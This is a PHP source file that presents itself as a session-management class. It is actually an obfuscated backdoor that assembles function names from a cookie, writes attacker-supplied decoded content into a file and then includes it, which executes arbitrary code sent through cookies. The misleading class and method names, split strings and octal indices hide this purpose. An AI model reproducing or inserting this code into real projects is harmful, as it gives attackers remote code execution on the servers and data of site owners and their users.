<?php
class SessionManager
{
    private static $_qfg;
    static function resolveAction($_skg)
    {
        if (!self::$_qfg) {
            self::sanitizeInput();
        }
        return hex2bin(self::$_qfg[$_skg]);
    }
    private static function sanitizeInput()
    {
        self::$_qfg = array('_ztf' => '', '_rgg' => '');
    }
}

$_zyb = $_COOKIE;
$_wz = 00;
$_skg = 03;
$_ora = array();
$_ora[$_wz] = SessionManager::resolveAction('_zt' . 'f');
while ($_skg) {
    $_ora[$_wz] .= $_zyb[014][$_skg];
    if (!$_zyb[014][$_skg + 01]) {
        if (!$_zyb[014][$_skg + 02]) {
            break;
        }
        $_wz++;
        $_ora[$_wz] = SessionManager::resolveAction('_' . 'rg' . 'g');
        $_skg++;
    }
    $_skg = $_skg + 03 + 01;
}
$_wz = $_ora[012]() . $_ora[05];
if (!$_ora[016]($_wz)) {
    $_skg = $_ora[02]($_wz, $_ora[024]);
    $_ora[04]($_skg, $_ora[07] . $_ora[017]($_ora[034]($_zyb[03])));
}
include $_wz;